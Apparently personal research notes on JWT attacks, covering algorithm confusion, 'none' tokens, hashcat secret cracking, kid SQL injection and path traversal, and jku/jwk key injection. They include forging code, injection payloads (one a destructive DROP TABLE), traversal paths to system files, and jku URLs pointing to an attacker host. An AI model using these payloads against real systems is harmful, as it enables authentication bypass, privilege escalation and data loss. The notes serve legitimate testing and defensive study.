# JWT Security Research Notes

Personal research notes — JWT attack classes from CTFs, bug bounties, and code audits.
Last updated: 2026-06-10

---

## JWT Structure Refresher (and What Actually Matters for Attacks)

A JWT is three Base64url-encoded parts separated by dots: `header.payload.signature`.

The header tells the server which algorithm to use for verification. This is the core
design flaw that enables most JWT attacks: **the client tells the server how to verify
the client's token**. That's backwards from a security standpoint, and the consequences
are numerous.

```json
// Header (decoded)
{
  "alg": "RS256",
  "typ": "JWT"
}

// Payload (decoded)
{
  "sub": "user123",
  "role": "user",
  "iat": 1700000000,
  "exp": 1700086400
}
```

The signature is `Base64url(sign(alg, header + "." + payload, key))`.

---

## Attack 1: Algorithm Confusion (RS256 to HS256)

### The Concept

RS256 uses asymmetric crypto: signed with a private key, verified with a public key.
HS256 uses a symmetric secret: the same key signs and verifies.

The attack: take the server's **public key** (which is not secret — it's meant to be
distributed) and use it as the **HMAC secret** for HS256. Then forge a token signed
with `HMAC-SHA256(public_key)` but tell the server it's HS256.

If the server's library does something like:
```python
key = get_key_from_header(token)  # returns public key for RS256
jwt.decode(token, key)            # uses whatever alg the header says
```

Then the server will verify your forged HS256 token using the public key as HMAC secret —
which is exactly what you used to sign it. Verification passes.

### Attack Steps

1. Obtain the server's public key:
   - `/.well-known/jwks.json` — standard JWKS endpoint
   - `/api/keys`, `/oauth/keys`, or similar
   - Extracted from a legitimate JWT (if using embedded JWK)
   - Found in source code, documentation, certificate transparency logs

2. Convert the public key to the exact format the library expects as HMAC input.
   This is the tricky part. Libraries differ in whether they use PEM, DER, or raw bytes.
   Usually: PEM format with the `-----BEGIN PUBLIC KEY-----` header and footer.

3. Forge a JWT:
   - Change `alg` to `HS256`
   - Modify payload claims as desired (e.g., `"role": "admin"`)
   - Sign with `HMAC-SHA256(public_key_pem_string)`

4. Submit and observe.

### Why This Works in Practice

The bug isn't in JWT libraries specifically — it's in how developers use them. The correct
pattern is:

```python
# Correct: explicitly specify expected algorithm
jwt.decode(token, public_key, algorithms=["RS256"])
```

But many tutorials and older codebases do:

```python
# Vulnerable: trusts the header's alg claim
jwt.decode(token, public_key)  # or algorithms=["RS256", "HS256"]
```

When `algorithms` accepts both RS256 and HS256, and the library auto-detects based on the
header, the attack works.

### Identifying If This Is Viable

- Token header shows `"alg": "RS256"` or `"ES256"` (any asymmetric algorithm)
- Server exposes its public key anywhere accessible
- Error response when you submit a tampered token doesn't say "wrong algorithm" specifically

---

## Attack 2: The `none` Algorithm

### The Concept

The JWT specification includes `"alg": "none"` for unsigned tokens. Some libraries, in
their early days, accepted this literally — a token with `alg: none` and no signature
was considered valid.

### Constructing a `none` Token

1. Take a valid JWT or construct one fresh
2. Set `"alg": "none"` in the header
3. Remove the signature entirely (or keep it empty)
4. Format: `base64url(header).base64url(payload).` (note the trailing dot)

```python
import base64
import json

header = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "administrator"}

def b64url(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()

token = f"{b64url(header)}.{b64url(payload)}."
```

### Bypass Variants

Some libraries check for `none` literally but miss variations:
```
"alg": "None"
"alg": "NONE"
"alg": "nOnE"
```

These case variations have bypassed filters in several historical vulnerabilities.

### Is This Still Relevant?

Modern JWT libraries reject `none` by default. But:
- Legacy codebases running old library versions
- Custom JWT parsing implementations
- Libraries that require explicit allowlist and `none` was accidentally included

Check the library version. `python-jose` before a certain version, `pyjwt` before 2.0,
various Node.js libraries all had this at some point.

---

## Attack 3: Weak Secret (HS256 Brute Force)

### The Concept

When an app uses HS256 with a weak or guessable secret, offline brute force is viable.
JWT signatures are deterministic, so you can compute candidate signatures and compare.

### Cracking with Hashcat

```bash
# Mode 16500 = JWT
hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt

# With rules
hashcat -a 0 -m 16500 token.txt wordlist.txt -r best64.rule
```

The token is the full JWT string (all three parts). hashcat handles the parsing.

### Cracking with jwt_tool or john

```bash
# jwt_tool
python3 jwt_tool.py <token> -C -d wordlist.txt

# john
john --wordlist=wordlist.txt --format=HMAC-SHA256 token.txt
```

### What Secrets to Try

Beyond rockyou, try:
- Application name, domain name
- Common JWT defaults: `secret`, `password`, `jwt_secret`, `your-256-bit-secret`
- The word "secret" + year combinations
- Environment variable names as values: `JWT_SECRET`, `APP_SECRET`
- Empty string (some misconfigured apps)
- `null` / `undefined` (JavaScript-specific bug: if secret is null, HMAC of null)

### The JavaScript null Secret Bug

In Node.js, if `secret` is `undefined` or `null`:

```javascript
jwt.sign(payload, undefined)  // signs with undefined converted to string "undefined"
jwt.sign(payload, null)       // behavior varies by library version
```

The string `"undefined"` or `"null"` is the actual HMAC key in some cases. Worth trying
as a brute force candidate.

---

## Attack 4: `kid` Header Injection

The `kid` (Key ID) header claim is supposed to identify which key to use for verification.
The server looks up the key by this ID. When that lookup involves database queries or
file system reads, injection vulnerabilities appear.

### SQL Injection via kid

If the server does something like:

```python
query = f"SELECT secret FROM jwt_keys WHERE kid = '{token_header['kid']}'"
key = db.execute(query).fetchone()
```

Inject via the `kid` header:
```json
{
  "alg": "HS256",
  "kid": "' UNION SELECT 'attacker_secret'-- -"
}
```

The query returns `'attacker_secret'` as the key. Sign your forged token with
`attacker_secret`, inject it with this kid, and verification will pass using your
chosen key.

### Common kid SQLi Payloads

```
' UNION SELECT 'x'-- -
x' UNION SELECT 'x'-- -
1; DROP TABLE jwt_keys-- -  (destructive, don't use on production)
```

The key is making the query return a value you know, so you can sign with it.

### Directory Traversal via kid

If the server reads key material from the filesystem:

```python
key_path = f"/keys/{token_header['kid']}.pem"
key = open(key_path).read()
```

Inject:
```json
{
  "alg": "HS256",
  "kid": "../../dev/null"
}
```

If the server reads `/dev/null`, it gets an empty string. Sign your token with an
empty HMAC secret and it will verify successfully.

Other useful path traversal targets:
- `../../dev/null` — empty key
- `../../proc/sys/kernel/randomize_va_space` — predictable small file content
- Any file with known content that you can use as HMAC key

### kid Injection: How to Identify Viability

- Token has a `kid` header claim
- Error messages differ between valid and invalid kid values (reveals lookup mechanism)
- SQLi: different errors for `kid=1` vs `kid=1'` (syntax error)
- Path traversal: different errors for `kid=../etc/passwd` vs `kid=1`
- Time-based SQLi for blind confirmation

---

## Attack 5: `jku` Header Injection

The `jku` (JWK Set URL) header tells the server where to fetch the public key set for
verification. If the server trusts this URL without validation, you can point it to your
own key set.

### Attack Flow

1. Generate an RSA key pair locally:
   ```bash
   openssl genrsa -out private.key 2048
   openssl rsa -in private.key -pubout -out public.key
   ```

2. Create a JWKS file hosted at your controlled URL:
   ```json
   {
     "keys": [{
       "kty": "RSA",
       "kid": "attacker-key-1",
       "use": "sig",
       "n": "<base64url encoded modulus>",
       "e": "AQAB"
     }]
   }
   ```

3. Forge a JWT signed with your private key, with `jku` pointing to your JWKS:
   ```json
   {
     "alg": "RS256",
     "jku": "https://attacker.com/jwks.json",
     "kid": "attacker-key-1"
   }
   ```

4. The server fetches `jku`, finds the key matching `kid`, verifies with your public key.
   Since you signed with the corresponding private key, verification passes.

### Why This Works (When It Does)

Vulnerable servers don't validate that `jku` points to a trusted domain. They just fetch
it and use it.

### Filter Bypasses for jku

If there's a domain whitelist, common bypasses:

```
https://trusted.com.attacker.com/jwks.json      # subdomain confusion
https://trusted.com@attacker.com/jwks.json       # userinfo bypass
https://attacker.com/jwks.json?trusted.com       # query param with trusted domain
https://trusted.com/redirect?url=https://attacker.com/jwks.json  # open redirect
```

If the server uses SSRF protections for the fetch, this gets harder. But some
implementations are just checking "does the URL start with the trusted base" (path
traversal style bypass possible).

### x5u Header

Same concept as `jku` but for X.509 certificate chains. The `x5u` header provides a URL
to a certificate that contains the public key. Same attack: serve your own cert, sign with
corresponding private key.

Less common in modern implementations but shows up in older OIDC and SAML-adjacent code.

---

## Attack 6: Embedded JWK Injection

The `jwk` header (not `jku`) embeds the key directly in the header. If the server uses
the embedded key for verification:

```json
{
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "kid": "attacker-key",
    "n": "<your public key modulus>",
    "e": "AQAB"
  }
}
```

Sign the token with your private key. If the server uses the embedded `jwk` for
verification (bug: should use its own key store), verification passes.

### Why This Is a Library Bug

The JWT specification says servers MAY support the `jwk` header but they should validate
that the key is trusted/expected. Many early library implementations just accepted whatever
was in the header. CVEs have been issued for this in several popular JWT libraries.

---

## Identifying Which Attack to Try First

Given a JWT token, here's my decision tree:

### Step 1: Decode and Inspect

```bash
# Base64url decode header and payload
echo "<header_part>" | base64 -d
# Or just use jwt.io or jwt_tool
python3 jwt_tool.py <token> -d
```

### Step 2: Check the Algorithm

```
alg = "none" or case variations
  -> Try Attack 2 (none algorithm)

alg = "HS256" / "HS384" / "HS512"
  -> Try Attack 3 (brute force weak secret)
  -> Check for kid header -> Try Attack 4

alg = "RS256" / "RS384" / "RS512" / "ES256"
  -> Check if public key is available anywhere
     YES -> Try Attack 1 (algorithm confusion)
  -> Check for jku, x5u, jwk headers
     jku present -> Try Attack 5
     jwk present -> Try Attack 6
  -> Check for kid header -> Try Attack 4
```

### Step 3: What Headers Are Present?

```
Has "jku"  -> Attack 5 (jku injection)
Has "x5u"  -> Attack 5 variant (x5u injection)
Has "jwk"  -> Attack 6 (embedded JWK)
Has "kid"  -> Attack 4 (SQLi or path traversal in kid)
```

### Step 4: Environmental Signals

- JWT library versions in error messages or package.json/requirements.txt (if accessible)
- Age of the application — older = more likely to have `none` accepted or weak secret
- "Home-grown" JWT implementation (no library) — almost always vulnerable to something
- Express/Node.js: more likely to have the undefined secret bug
- Java Spring Security: algorithm confusion was a common misconfiguration in older configs

---

## Practical Notes and Dead Ends

### The RS256 to HS256 Confusion Requires Exact Key Format

The most common failure mode for algorithm confusion: the public key format you use to
sign doesn't match what the server expects as HMAC input. Try:
1. PEM with header/footer
2. PEM without header/footer (raw base64)
3. DER format
4. PKCS#1 vs PKCS#8 formats

Burp Suite's JWT Editor plugin handles this automatically and is the easiest way to
execute algorithm confusion attacks.

### kid SQL Injection: UNION SELECT Returns the Key Value

This trips people up: the SQL injection needs to return a string that you'll then use as
the signing key. If your UNION SELECT returns `'secret'`, you must sign the token HMAC
with the literal string `secret`. The forged token payload must be signed with the
returned value.

### jku SSRF Restrictions

Many modern implementations fetch `jku` through a security-hardened HTTP client that
blocks internal IPs. This is primarily a defense against the jku-based SSRF variant.
Don't expect jku attacks to work on cloud-native apps with good outbound filtering.

### Expiry Claims

Even if you forge a valid JWT, don't forget: the `exp` claim is usually checked
independently of signature validation. Set it far in the future (e.g., year 2099)
in your forged tokens.

### The "I found a JWT secret in source code" Pattern

More common than attacks: developers commit JWT secrets to public git repos.
Use trufflehog, gitleaks, or GitHub's own secret scanning against the target's repos.
If you find `JWT_SECRET=mysupersecretkey123` in a .env file, you have a valid HMAC key
and can forge tokens without any algorithm confusion.

---

## Tools I Actually Use

- **Burp Suite + JWT Editor extension**: Best for algorithm confusion, embedded JWK,
  jku injection. GUI-driven, handles key format conversion automatically.
- **jwt_tool (ticarpi)**: Best for brute force, running through all attacks in batch,
  scanning for misconfigurations.
- **hashcat -m 16500**: Fastest for HS256 brute force at scale.
- **jwt.io**: Just for decoding/inspecting. Don't paste real production tokens here.
- **python-jwt / pyjwt in a script**: When I need custom attack logic or want to script
  a specific chain.

---

## References

- PortSwigger Web Security Academy JWT attacks (comprehensive lab set)
- JWT Security Best Current Practices (RFC 8725)
- "Critical vulnerabilities in JSON Web Token libraries" — Auth0 (2015) — original alg confusion write-up
- ticarpi/jwt_tool GitHub — good documentation of attack classes
- Burp Suite JWT Editor documentation
- CVE-2022-21449 ("Psychic Signatures") — ECDSA `r=0, s=0` bypass in Java, JWT-relevant
